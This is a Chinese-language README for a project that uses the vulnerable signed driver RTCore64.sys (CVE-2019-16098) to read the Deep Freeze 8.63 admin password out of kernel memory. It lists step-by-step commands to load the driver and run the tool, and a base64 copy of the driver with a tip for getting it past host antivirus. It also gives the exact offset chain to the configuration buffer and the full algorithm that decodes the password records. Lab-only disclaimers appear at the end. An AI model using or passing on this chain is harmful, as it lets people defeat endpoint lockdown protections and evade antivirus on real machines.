# ndfs — Deep Freeze 8.63 密码 BYOVD 取证（VMware 实验机）

本文件夹整理了「用 BYOVD 驱动读取 Deep Freeze 8.63 本地管理密码」的全部产物。
最终结论：实验机（Win10 22H2 19045.2965）中，仅用 **RTCore64.sys**（MSI 签名有效，
CVE-2019-16098）的任意内核读原语，读出当前密码 **`789`**（记录 id=0x80000011，
seed=0x1453F3D6，len=8），全程未用测试签名驱动 / GDB stub / DfReader 参与最终读取。

## 目录结构

```
ndfs/
├─ README.md                          本说明
├─ src/
│  ├─ df_byovd_dump.c                 最终 BYOVD 工具源码（RTCore64 任意读 + 解码）
│  └─ build.bat                       MSVC 构建脚本（vcvars64 → cl /MT）
├─ bin/
│  ├─ df_byovd_final2.exe             编译产物（放进虚拟机 C:\byovd 后运行）
│  ├─ RTCore64.sys                    BYOVD 驱动（已从 b64 直接解码，14024 字节）
│  └─ RTCore64.b64                    BYOVD 驱动 base64（备份，宿主机杀软删除 .sys 时用）
├─ scripts/
│  ├─ run_final2.bat                  虚拟机内运行脚本（假设文件在 C:\byovd）
│  ├─ pwrec.py                        记录解码/编码脚本（base 0x3AA）
│  ├─ scan_globals_gdb.py             VMware GDB stub：确认 .data 全局偏移（离线用）
│  └─ pdb_dbghelp2.py                 dbghelp + 微软符号服务器读 PDB 结构偏移
├─ evidence/
│  ├─ out_final2.txt                  VM 内最终运行输出（含 pw="789"）
│  └─ df_byovd_final2_dump.bin        VM 内读出的 47543 字节配置缓冲
└─ docs/
   ├─ REPORT_byovd.md                 BYOVD 方案完整报告（偏移表、踩坑、命令）
   └─ report_deepfreeze_password.md   早期 Deep Freeze 密码机制完整报告
```

## 快速复现（VM 内，Administrator）

1. 在实验 VM 中建 `C:\byovd`，放入 `df_byovd_final2.exe` 与 `bin\RTCore64.sys`；
   若 `.sys` 被杀软删除，则把 `RTCore64.b64` 放进 VM 后解码：
   ```
   certutil -decode RTCore64.b64 C:\byovd\RTCore64.sys
   ```
2. 运行（工具会自己创建/启动 `RTCore64` 服务并打开 `\\.\RTCore64`）：
   ```
   C:\byovd\df_byovd_final2.exe > C:\byovd\out_final2.txt 2>&1
   ```
3. 预期输出：
   ```
   [*] DeepFrz.sys base = ...
   [*] ctx global  = ...
   [*] X           = ...
   [*] config buf  = ... (size=47543)
   [*] read 47543 bytes, magic=1712B9B7
     rec[00] id=80000011 seed=1453F3D6 len=8 pw="789"
   ```
4. 清理：`sc stop RTCore64`、`sc delete RTCore64`。Dump 可用 `scripts\pwrec.py evidence\df_byovd_final2_dump.bin` 复核。

## 读取链（关键偏移，已用 19041.2965 PDB 核对）

```
DeepFrz.sys 基址（NtQuerySystemInformation SystemModuleInformation）
  + 0x2F070  -> ctx      （.data 内全局指针，跨重启固定 RVA）
  ctx+0x300  -> X
  X+0x80078  -> config buffer（47543 字节，头 magic B7 B9 12 17）
  buf+0x3AA + i*0x92     -> 20 条密码记录
```

记录解码：`state = seed`（完整 32 位参与第一次运算），每字符
`state = ((state/0xB1)*2 + (state%0xB1)*0x7F55) & 0xFFFF`，
`char = 记录[0x12+2*i] ^ (state&0xFF)`。

踩坑要点：句柄表项 ObjectPointerBits 在 qword bit 20（且项指向 OBJECT_HEADER，
FILE_OBJECT 在 +0x30），以及密码解码首步要保留完整 32 位 seed——详见 docs/REPORT_byovd.md。

## 提示

- 驱动文件为 MSI 签名的 RTCore64.sys（SHA256 01AA278B07B58DC46C84BD0B1B5C8E9EE4E62EA0BF7A695862444AF32E87F1FD，
  签名状态 Valid，签名者 MICRO-STAR INTERNATIONAL CO., LTD.），已直接解码为 `bin\RTCore64.sys`（14024 字节）；
  另保留 `bin\RTCore64.b64` 作为备份，方便宿主机安全软件删除 `.sys` 后再解码。
- 仅用于隔离 VM 实验/授权测试环境。
- 仅允许学习使用